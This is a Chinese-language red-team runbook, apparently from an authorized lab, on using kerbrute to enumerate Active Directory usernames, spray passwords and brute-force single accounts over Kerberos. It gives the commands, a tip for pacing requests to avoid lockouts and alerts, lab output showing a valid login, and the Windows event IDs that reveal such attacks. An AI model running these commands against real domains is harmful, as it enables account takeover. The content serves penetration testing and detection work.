# Kerbrute 用户名枚举与密码喷洒（R-TOOL-01）

- 适用系统与版本：Linux；实测 kerbrute v1.0.3（Kali Rolling 2026.3，WSL2）。
- 前提：能访问 KDC 的 88 端口；目标在授权范围内；连续失败会触发账户锁定策略，先用最小字典估算尝试次数。
- 占位符：`<KDC>`（如 `dc.lab.local` 或 `IP:88`）、`<DOMAIN>`、`<USERS>`、`<PASSWORD>`。
- 证据状态：靶场实测（`work/redteam/lab-20261230/raw/run1.txt` 第 5–92 行）。

## 用户名枚举

```bash
# userenum：逐个用户名发 AS-REQ；存在返回 KDC_ERR_PREAUTH_REQUIRED，输错域名退化为静默
kerbrute userenum --dc <KDC> -d <DOMAIN> <USERS>
# 放慢速度：单线程每个请求间隔 300ms，避免触发锁定或告警
kerbrute userenum --dc <KDC> -d <DOMAIN> <USERS> --delay 300
```

实测（`run1.txt` 18–21、36–41 行）：5 个用户名测出 3 个 `[+] VALID USERNAME`，`Done! Tested 5 usernames (3 valid) in 0.002 seconds`；加 `--delay 300` 后同一集合用时 1.502 秒并打印 `Delay set. Using single thread and delaying 300ms between attempts`。域名大小写（`LAB.LOCAL`）不影响结果。

## 密码喷洒与单用户爆破

```bash
# passwordspray：同一口令对整份用户名单各试一次，避免同一账户连续失败被锁
kerbrute passwordspray --dc <KDC> -d <DOMAIN> <USERS> <PASSWORD>
# bruteuser：已知用户名时用口令字典逐条尝试
kerbrute bruteuser --dc <KDC> -d <DOMAIN> <PASSWORDS> <USERNAME>
```

实测（`run1.txt` 55–56、71–72 行）：`[+] VALID LOGIN: alice:<PASSWORD>`，`Done! Tested 5 logins (1 successes)`。

## 失败输出与下一分支

- 域名写错：`Done! Tested 5 usernames (0 valid) in 0.001 seconds`，退出码仍为 0（`run1.txt` 74–85 行）。判读：先核对 `<DOMAIN>` 与 KDC 是否匹配，再怀疑用户名。
- 端口不通/无 KDC：先 `nc -zv <KDC_IP> 88` 确认。
- 需要拿票据验证结果：`kinit <USER>@<DOMAIN>` + `klist`（`run1.txt` 86–92 行 `klist -k <keytab>` 列出 `host/...` 的 kvno 2 条目）。

## 对应检测观测

- 事件 4768（TGT 请求）短时间大量不同账户、UserNames 不存在时同样落盘；事件 4771（预认证失败）。
- 事件 4625 失败类型 0x18（错误口令）在 `passwordspray` 场景横向散布，同一口令源 IP 覆盖多账户。

## 来源与许可

- kerbrute v1.0.3（ropnop），BSD-3-Clause；实测输出见 `work/redteam/lab-20261230/raw/run1.txt`。
